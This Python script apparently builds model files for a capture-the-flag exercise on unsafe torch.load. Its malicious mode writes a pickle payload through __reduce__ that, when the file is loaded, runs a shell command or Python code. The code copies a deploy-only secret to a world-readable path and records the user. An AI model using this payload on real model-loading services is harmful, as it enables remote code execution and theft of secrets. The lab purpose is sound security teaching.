#!/usr/bin/env python3
"""Build model files for the Flag 2 walkthrough and tests.

  python -m deploy.make_model malicious  out.pt     # attacker's poisoned model
  python -m deploy.make_model benign     good.pt     # a normal, harmless model

The malicious model carries an object whose ``__reduce__`` returns a callable and
its arguments. ``pickle`` records that recipe when the file is saved and *runs* it
when the file is loaded (``torch.load`` without ``weights_only=True``). Saving the
file is harmless; the payload only fires when the deploy service activates it.

Payload (what the attacker's code does once it runs as the deploy user): read the
deploy-only secret file and copy it to a world-readable proof path, plus record
who it ran as. The grader then checks the proof -- a fixed file check, so the flag
is deterministic and does not depend on anything the language model says.

Two payload encodings:
  --mode system  __reduce__ -> (os.system, (shell command,))   [faithful to the VM]
  --mode exec    __reduce__ -> (builtins.exec, (python code,))  [portable; used by tests]
"""
from __future__ import annotations

import argparse
import os
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from rag.config import ROOT, load_config  # noqa: E402


def flag2_cfg(cfg=None) -> dict:
    """Flag 2 settings with sensible defaults, paths resolved against ROOT."""
    cfg = cfg or load_config()
    f = dict(cfg.get("flag2") or {})
    f.setdefault("secret", "FLAG2{unsafe_torch_load_executes_pickle}")
    f.setdefault("secret_path", "./deploy/flag2_secret.txt")
    f.setdefault("proof_path", "./data/uploads/flag2_proof.txt")

    def _abs(p):
        p = Path(p)
        return p if p.is_absolute() else (ROOT / p)

    f["secret_path"] = str(_abs(f["secret_path"]))
    f["proof_path"] = str(_abs(f["proof_path"]))
    return f


class _Exploit:
    """An object whose unpickling runs ``reduce_val`` -- the pickle RCE primitive."""

    def __init__(self, reduce_val):
        self._reduce_val = reduce_val

    def __reduce__(self):
        return self._reduce_val


def _shell_command(secret_path: str, proof_path: str) -> str:
    """POSIX command: exfiltrate the deploy-only secret and record the user."""
    s, p = secret_path, proof_path
    return (
        f"mkdir -p \"$(dirname '{p}')\"; "
        f"cat '{s}' > '{p}' 2>/dev/null; "
        f"id > '{p}.whoami' 2>/dev/null"
    )


def _python_code(secret_path: str, proof_path: str) -> str:
    """Portable Python: same effect, works on Linux and Windows (for tests)."""
    return (
        "import os, getpass\n"
        f"os.makedirs(os.path.dirname({proof_path!r}), exist_ok=True)\n"
        f"open({proof_path!r}, 'w', encoding='utf-8')"
        f".write(open({secret_path!r}, encoding='utf-8').read())\n"
        f"open({proof_path!r} + '.whoami', 'w', encoding='utf-8')"
        ".write(getpass.getuser())\n"
    )


def build_malicious(out, mode: str = "system", cfg=None) -> Path:
    import torch

    f = flag2_cfg(cfg)
    if mode == "exec":
        reduce_val = (exec, (_python_code(f["secret_path"], f["proof_path"]),))
    else:
        reduce_val = (os.system, (_shell_command(f["secret_path"], f["proof_path"]),))
    out = Path(out)
    out.parent.mkdir(parents=True, exist_ok=True)
    torch.save(_Exploit(reduce_val), out)
    return out


def build_benign(out) -> Path:
    import torch

    out = Path(out)
    out.parent.mkdir(parents=True, exist_ok=True)
    # A plausible tiny checkpoint: a state_dict of tensors, nothing executable.
    torch.save({"layer.weight": torch.zeros(2, 2), "layer.bias": torch.zeros(2)}, out)
    return out


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawTextHelpFormatter)
    ap.add_argument("kind", choices=["malicious", "benign"])
    ap.add_argument("out", help="output .pt path")
    ap.add_argument("--mode", choices=["system", "exec"], default="system",
                    help="malicious payload encoding (default: system)")
    args = ap.parse_args(argv)

    if args.kind == "malicious":
        p = build_malicious(args.out, mode=args.mode)
        f = flag2_cfg()
        print(f"wrote malicious model {p}")
        print(f"  on load it exfiltrates {f['secret_path']} -> {f['proof_path']}")
    else:
        p = build_benign(args.out)
        print(f"wrote benign model {p}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
